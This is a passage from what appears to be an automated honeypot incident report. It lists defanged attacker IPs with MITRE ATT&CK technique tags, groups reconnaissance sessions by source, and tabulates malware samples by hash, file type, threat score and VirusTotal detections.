| IR-b6fdb439a8e1 | HIGH | `92.118.39[.]71` | 2026-12-28 04:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-aa9db7bf9522 | HIGH | `92.118.39[.]71` | 2026-12-28 04:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a824c59ca3bb | HIGH | `92.118.39[.]71` | 2026-12-28 04:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8714a20b3ee5 | HIGH | `92.118.39[.]71` | 2026-12-28 04:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4ddec7dcfb04 | HIGH | `92.118.39[.]71` | 2026-12-28 04:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-736f7cf52a23 | HIGH | `92.118.39[.]71` | 2026-12-28 04:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cafde8da5f08 | HIGH | `92.118.39[.]71` | 2026-12-28 04:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f8fa1a32c9c7 | HIGH | `92.118.39[.]71` | 2026-12-28 04:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1bb2e9553c6f | HIGH | `39.104.80[.]1` | 2026-12-28 04:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-717263481cd8 | HIGH | `92.118.39[.]71` | 2026-12-28 04:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-52657177a333 | HIGH | `182.254.135[.]172` | 2026-12-28 04:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f483235f909f | HIGH | `47.84.32[.]159` | 2026-12-28 04:36 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6aa9bb6402d5 | HIGH | `78.155.66[.]30` | 2026-12-28 04:37 | Y | 9 | 0 | `T1057 · T1078 · T1083` |
| IR-5386d742d58f | HIGH | `128.199.32[.]98` | 2026-12-28 04:37 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bf80b6e08b70 | HIGH | `35.206.177[.]162` | 2026-12-28 04:38 | Y | 2 | 0 | `T1078` |
| IR-844641453a77 | HIGH | `35.206.177[.]162` | 2026-12-28 04:38 | Y | 1 | 0 | `T1078` |
| IR-44dc83cbbec2 | HIGH | `35.206.177[.]162` | 2026-12-28 04:38 | Y | 2 | 0 | `T1078` |
| IR-30fc82310dbd | HIGH | `35.206.177[.]162` | 2026-12-28 04:38 | Y | 0 | 0 | `T1078` |
| IR-6100d65f1849 | HIGH | `35.206.177[.]162` | 2026-12-28 04:38 | Y | 13 | 0 | `T1078` |
| IR-b464f6c72d75 | HIGH | `161.248.189[.]68` | 2026-12-28 04:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-293b31160708 | HIGH | `5.135.179[.]178` | 2026-12-28 04:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6b677e78a37d | HIGH | `35.210.93[.]182` | 2026-12-28 04:49 | Y | 2 | 0 | `T1078` |
| IR-5f85136cfb40 | HIGH | `82.156.216[.]123` | 2026-12-28 04:54 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2b806aade5cb | HIGH | `47.251.16[.]17` | 2026-12-28 05:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ff2ccc2bde07 | HIGH | `118.178.127[.]140` | 2026-12-28 05:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-94fa41e9e0ce | HIGH | `77.90.185[.]29` | 2026-12-28 05:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f0d13bdfb5ea | HIGH | `138.226.239[.]234` | 2026-12-28 05:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9e6f0c83f7c7 | HIGH | `152.32.172[.]117` | 2026-12-28 05:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-675acd4d697b | HIGH | `35.206.176[.]149` | 2026-12-28 05:14 | Y | 2 | 0 | `T1078` |
| IR-58550f466a22 | HIGH | `118.195.148[.]167` | 2026-12-28 05:20 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f7bdcb9b3485 | HIGH | `47.237.125[.]170` | 2026-12-28 05:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d413ce01bf59 | HIGH | `82.157.8[.]39` | 2026-12-28 05:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7480ee5e4235 | HIGH | `115.191.18[.]114` | 2026-12-28 05:30 | Y | 0 | 0 | `T1078 · T1592` |
| IR-88dcf6b7e6e0 | HIGH | `47.253.148[.]199` | 2026-12-28 05:35 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a2186567cd66 | HIGH | `47.238.192[.]129` | 2026-12-28 05:48 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a169b9698c9d | HIGH | `47.236.66[.]135` | 2026-12-28 05:48 | Y | 0 | 0 | `T1078 · T1592` |
| IR-23f7763c2af9 | HIGH | `66.116.253[.]243` | 2026-12-28 05:56 | Y | 0 | 0 | `T1078 · T1592` |
| IR-627f8d2f8da9 | HIGH | `178.204.224[.]117` | 2026-12-28 05:57 | Y | 9 | 0 | `T1057 · T1078 · T1083` |
| IR-f623bc3ec0c1 | HIGH | `193.47.62[.]147` | 2026-12-28 06:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-787f23369ef6 | HIGH | `201.48.112[.]193` | 2026-12-28 06:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-26f30d854d0b | HIGH | `92.118.39[.]63` | 2026-12-28 06:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-60d8d70345f0 | HIGH | `92.118.39[.]63` | 2026-12-28 06:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7ee0dee6d916 | HIGH | `91.126.95[.]174` | 2026-12-28 06:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6497dc567bfe | HIGH | `92.118.39[.]63` | 2026-12-28 06:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c634e3efabcd | HIGH | `143.244.180[.]103` | 2026-12-28 06:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-106c5ecb64cf | HIGH | `92.118.39[.]63` | 2026-12-28 06:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-32b219143200 | HIGH | `8.222.235[.]129` | 2026-12-28 06:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-344c5f99f1a5 | HIGH | `92.118.39[.]63` | 2026-12-28 06:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6e307d13b258 | HIGH | `14.103.18[.]123` | 2026-12-28 06:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8b58cf7bf69f | HIGH | `128.1.42[.]111` | 2026-12-28 06:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5670a3f604b6 | HIGH | `92.118.39[.]63` | 2026-12-28 06:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
_… 217 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `186.195.16[.]41` | **2** | 2026-12-28 03:11 | 2026-12-28 04:09 | 3m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2026-12-28 13:08 | 2026-12-28 14:25 | 1m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]168` | **2** | 2026-12-28 05:21 | 2026-12-28 06:52 | 0m | 0 | `T1592` | 🟢 LOW |
| `87.251.64[.]143` | **2** | 2026-12-28 09:42 | 2026-12-28 10:35 | 0m | 0 | `T1592` | 🟢 LOW |
| `103.118.50[.]227` | 1 | 2026-12-28 10:19 | 2026-12-28 10:21 | 120s | 0 | `T1592` | 🟢 LOW |
| `106.12.146[.]250` | 1 | 2026-12-28 12:56 | 2026-12-28 12:58 | 120s | 0 | `T1592` | 🟢 LOW |
| `109.254.131[.]9` | 1 | 2026-12-28 03:11 | 2026-12-28 03:11 | 13s | 0 | `T1592` | 🟢 LOW |
| `114.111.18[.]51` | 1 | 2026-12-28 16:55 | 2026-12-28 16:57 | 120s | 0 | `T1592` | 🟢 LOW |
| `115.28.198[.]131` | 1 | 2026-12-28 17:18 | 2026-12-28 17:19 | 79s | 0 | `T1592` | 🟢 LOW |
| `118.196.68[.]35` | 1 | 2026-12-28 19:20 | 2026-12-28 19:22 | 120s | 0 | `T1592` | 🟢 LOW |
| `118.208.236[.]229` | 1 | 2026-12-28 09:42 | 2026-12-28 09:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `134.209.104[.]151` | 1 | 2026-12-28 06:36 | 2026-12-28 06:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `14.103.103[.]131` | 1 | 2026-12-28 16:03 | 2026-12-28 16:05 | 120s | 0 | `T1592` | 🟢 LOW |
| `143.198.165[.]142` | 1 | 2026-12-28 07:10 | 2026-12-28 07:10 | 0s | 0 | `T1592` | 🟢 LOW |
| `148.153.56[.]174` | 1 | 2026-12-28 20:17 | 2026-12-28 20:17 | 0s | 0 | `T1592` | 🟢 LOW |
| `151.243.11[.]172` | 1 | 2026-12-28 18:42 | 2026-12-28 18:42 | 3s | 0 | `T1592` | 🟢 LOW |
| `151.243.11[.]173` | 1 | 2026-12-28 18:42 | 2026-12-28 18:42 | 4s | 0 | `T1592` | 🟢 LOW |
| `151.245.151[.]101` | 1 | 2026-12-28 17:48 | 2026-12-28 17:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `151.245.151[.]126` | 1 | 2026-12-28 17:07 | 2026-12-28 17:07 | 0s | 0 | `T1592` | 🟢 LOW |
| `151.245.151[.]234` | 1 | 2026-12-28 17:44 | 2026-12-28 17:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `152.32.211[.]187` | 1 | 2026-12-28 18:29 | 2026-12-28 18:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `156.232.100[.]95` | 1 | 2026-12-28 17:05 | 2026-12-28 17:05 | 0s | 0 | `T1592` | 🟢 LOW |
| `159.223.33[.]0` | 1 | 2026-12-28 07:52 | 2026-12-28 07:52 | 5s | 0 | `T1592` | 🟢 LOW |
| `162.35.38[.]215` | 1 | 2026-12-28 08:03 | 2026-12-28 08:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `165.154.134[.]92` | 1 | 2026-12-28 19:48 | 2026-12-28 19:48 | 5s | 0 | `T1592` | 🟢 LOW |
| `165.154.162[.]4` | 1 | 2026-12-28 19:52 | 2026-12-28 19:52 | 5s | 0 | `T1592` | 🟢 LOW |
| `165.227.55[.]4` | 1 | 2026-12-28 03:06 | 2026-12-28 03:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.235.40[.]131` | 1 | 2026-12-28 11:09 | 2026-12-28 11:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]245` | 1 | 2026-12-28 07:08 | 2026-12-28 07:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.56.107[.]22` | 1 | 2026-12-28 17:33 | 2026-12-28 17:33 | 5s | 0 | `T1592` | 🟢 LOW |
| `176.105.193[.]15` | 1 | 2026-12-28 18:02 | 2026-12-28 18:02 | 12s | 0 | `T1592` | 🟢 LOW |
| `18.218.118[.]203` | 1 | 2026-12-28 07:41 | 2026-12-28 07:41 | 9s | 0 | `T1592` | 🟢 LOW |
| `18.225.7[.]162` | 1 | 2026-12-28 06:00 | 2026-12-28 06:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `180.194.197[.]236` | 1 | 2026-12-28 11:14 | 2026-12-28 11:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `180.250.187[.]6` | 1 | 2026-12-28 03:29 | 2026-12-28 03:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `184.105.247[.]196` | 1 | 2026-12-28 12:01 | 2026-12-28 12:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-28 06:24 | 2026-12-28 06:25 | 29s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-28 08:28 | 2026-12-28 08:30 | 120s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-28 11:05 | 2026-12-28 11:07 | 120s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-28 19:29 | 2026-12-28 19:30 | 33s | 0 | `T1592` | 🟢 LOW |
| `188.165.236[.]174` | 1 | 2026-12-28 06:49 | 2026-12-28 06:49 | 2s | 0 | `T1592` | 🟢 LOW |
| `192.248.150[.]180` | 1 | 2026-12-28 17:15 | 2026-12-28 17:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]147` | 1 | 2026-12-28 03:49 | 2026-12-28 03:49 | 1s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `196.171.64[.]246` | 1 | 2026-12-28 20:20 | 2026-12-28 20:20 | 18s | 0 | `T1592` | 🟢 LOW |
| `20.163.34[.]117` | 1 | 2026-12-28 12:47 | 2026-12-28 12:47 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.40.252[.]132` | 1 | 2026-12-28 12:36 | 2026-12-28 12:36 | 9s | 0 | `T1592` | 🟢 LOW |
| `203.55.131[.]5` | 1 | 2026-12-28 18:25 | 2026-12-28 18:25 | 14s | 0 | `T1592` | 🟢 LOW |
| `213.177.179[.]80` | 1 | 2026-12-28 04:21 | 2026-12-28 04:21 | 10s | 0 | `T1592` | 🟢 LOW |
| `213.230.87[.]97` | 1 | 2026-12-28 15:03 | 2026-12-28 15:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `216.226.77[.]113` | 1 | 2026-12-28 20:03 | 2026-12-28 20:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `216.226.78[.]120` | 1 | 2026-12-28 20:19 | 2026-12-28 20:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `216.228.25[.]42` | 1 | 2026-12-28 10:05 | 2026-12-28 10:05 | 0s | 0 | `T1592` | 🟢 LOW |
| `216.30.146[.]45` | 1 | 2026-12-28 18:46 | 2026-12-28 18:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `218.59.185[.]190` | 1 | 2026-12-28 04:14 | 2026-12-28 04:14 | 11s | 0 | `T1592` | 🟢 LOW |
| `218.90.138[.]78` | 1 | 2026-12-28 12:53 | 2026-12-28 12:55 | 120s | 0 | `T1592` | 🟢 LOW |
| `27.35.230[.]28` | 1 | 2026-12-28 07:52 | 2026-12-28 07:52 | 11s | 0 | `T1592` | 🟢 LOW |
| `3.129.187[.]38` | 1 | 2026-12-28 17:46 | 2026-12-28 17:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.136[.]135` | 1 | 2026-12-28 03:29 | 2026-12-28 03:29 | 3s | 0 | `T1592` | 🟢 LOW |
| `35.206.176[.]149` | 1 | 2026-12-28 05:14 | 2026-12-28 05:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.177[.]162` | 1 | 2026-12-28 04:38 | 2026-12-28 04:38 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.160[.]35` | 1 | 2026-12-28 11:51 | 2026-12-28 11:51 | 2s | 0 | `T1592` | 🟢 LOW |
| `35.210.76[.]56` | 1 | 2026-12-28 04:02 | 2026-12-28 04:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.93[.]182` | 1 | 2026-12-28 04:49 | 2026-12-28 04:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.237.89[.]18` | 1 | 2026-12-28 18:51 | 2026-12-28 18:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `36.134.203[.]156` | 1 | 2026-12-28 09:11 | 2026-12-28 09:13 | 120s | 0 | `T1592` | 🟢 LOW |
| `37.192.211[.]74` | 1 | 2026-12-28 16:10 | 2026-12-28 16:10 | 0s | 0 | `T1592` | 🟢 LOW |
| `4.249.18[.]26` | 1 | 2026-12-28 07:18 | 2026-12-28 07:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-28 08:35 | 2026-12-28 08:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-28 12:42 | 2026-12-28 12:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-28 16:06 | 2026-12-28 16:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `46.98.61[.]87` | 1 | 2026-12-28 04:21 | 2026-12-28 04:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `47.243.125[.]19` | 1 | 2026-12-28 18:15 | 2026-12-28 18:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `61.142.44[.]132` | 1 | 2026-12-28 16:49 | 2026-12-28 16:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `62.210.198[.]27` | 1 | 2026-12-28 13:29 | 2026-12-28 13:29 | 32s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]167` | 1 | 2026-12-28 05:30 | 2026-12-28 05:30 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]3` | 1 | 2026-12-28 03:50 | 2026-12-28 03:50 | 4s | 0 | `T1592` | 🟢 LOW |
| `65.49.1[.]162` | 1 | 2026-12-28 09:37 | 2026-12-28 09:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]159` | 1 | 2026-12-28 19:47 | 2026-12-28 19:47 | 3s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]66` | 1 | 2026-12-28 06:51 | 2026-12-28 06:51 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]66` | 1 | 2026-12-28 19:46 | 2026-12-28 19:47 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]137` | 1 | 2026-12-28 07:49 | 2026-12-28 07:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]180` | 1 | 2026-12-28 18:58 | 2026-12-28 18:58 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]222` | 1 | 2026-12-28 06:55 | 2026-12-28 06:55 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]179` | 1 | 2026-12-28 19:46 | 2026-12-28 19:47 | 11s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]198` | 1 | 2026-12-28 20:52 | 2026-12-28 20:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]199` | 1 | 2026-12-28 19:48 | 2026-12-28 19:49 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]126` | 1 | 2026-12-28 05:53 | 2026-12-28 05:55 | 120s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]212` | 1 | 2026-12-28 05:53 | 2026-12-28 05:53 | 13s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]231` | 1 | 2026-12-28 20:53 | 2026-12-28 20:53 | 10s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]41` | 1 | 2026-12-28 06:54 | 2026-12-28 06:54 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]74` | 1 | 2026-12-28 06:51 | 2026-12-28 06:51 | 3s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]87` | 1 | 2026-12-28 18:59 | 2026-12-28 18:59 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]93` | 1 | 2026-12-28 19:48 | 2026-12-28 19:48 | 13s | 0 | `T1592` | 🟢 LOW |
| `66.132.224[.]226` | 1 | 2026-12-28 05:54 | 2026-12-28 05:54 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.224[.]232` | 1 | 2026-12-28 06:53 | 2026-12-28 06:54 | 18s | 0 | `T1592` | 🟢 LOW |
| `66.132.224[.]238` | 1 | 2026-12-28 08:07 | 2026-12-28 08:07 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.224[.]79` | 1 | 2026-12-28 18:57 | 2026-12-28 18:58 | 14s | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | 1 | 2026-12-28 18:21 | 2026-12-28 18:21 | 8s | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | 1 | 2026-12-28 20:44 | 2026-12-28 20:45 | 64s | 0 | `T1592` | 🟢 LOW |
| `71.6.134[.]234` | 1 | 2026-12-28 16:58 | 2026-12-28 16:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `71.6.146[.]130` | 1 | 2026-12-28 08:18 | 2026-12-28 08:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `71.6.154[.]144` | 1 | 2026-12-28 06:36 | 2026-12-28 06:36 | 10s | 0 | `T1592` | 🟢 LOW |
| `71.6.232[.]27` | 1 | 2026-12-28 08:46 | 2026-12-28 08:46 | 8s | 0 | `T1592` | 🟢 LOW |
| `74.235.141[.]66` | 1 | 2026-12-28 17:46 | 2026-12-28 17:47 | 10s | 0 | `T1592` | 🟢 LOW |
| `77.226.241[.]53` | 1 | 2026-12-28 03:40 | 2026-12-28 03:42 | 120s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]168` | 1 | 2026-12-28 09:30 | 2026-12-28 09:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]168` | 1 | 2026-12-28 12:02 | 2026-12-28 12:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]168` | 1 | 2026-12-28 14:31 | 2026-12-28 14:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]168` | 1 | 2026-12-28 17:06 | 2026-12-28 17:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]168` | 1 | 2026-12-28 19:45 | 2026-12-28 19:45 | 0s | 0 | `T1592` | 🟢 LOW |
| `78.154.184[.]168` | 1 | 2026-12-28 07:24 | 2026-12-28 07:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.66.83[.]43` | 1 | 2026-12-28 08:47 | 2026-12-28 08:47 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.82.77[.]139` | 1 | 2026-12-28 04:51 | 2026-12-28 04:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]179` | 1 | 2026-12-28 15:11 | 2026-12-28 15:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]179` | 1 | 2026-12-28 17:27 | 2026-12-28 17:27 | 0s | 0 | `T1592` | 🟢 LOW |
| `83.171.89[.]209` | 1 | 2026-12-28 02:58 | 2026-12-28 03:00 | 120s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-28 04:07 | 2026-12-28 04:07 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-28 07:49 | 2026-12-28 07:49 | 10s | 0 | `T1592` | 🟢 LOW |
| `87.251.64[.]141` | 1 | 2026-12-28 11:11 | 2026-12-28 11:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `89.248.172[.]12` | 1 | 2026-12-28 08:43 | 2026-12-28 08:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]10` | 1 | 2026-12-28 04:00 | 2026-12-28 04:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]10` | 1 | 2026-12-28 08:39 | 2026-12-28 08:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]10` | 1 | 2026-12-28 12:01 | 2026-12-28 12:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]14` | 1 | 2026-12-28 09:29 | 2026-12-28 09:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]14` | 1 | 2026-12-28 17:03 | 2026-12-28 17:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]50` | 1 | 2026-12-28 08:54 | 2026-12-28 08:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]56` | 1 | 2026-12-28 10:57 | 2026-12-28 10:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]63` | 1 | 2026-12-28 06:18 | 2026-12-28 06:19 | 10s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]71` | 1 | 2026-12-28 03:17 | 2026-12-28 03:17 | 5s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `93.174.93[.]12` | 1 | 2026-12-28 08:43 | 2026-12-28 08:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `93.176.34[.]126` | 1 | 2026-12-28 16:26 | 2026-12-28 16:26 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
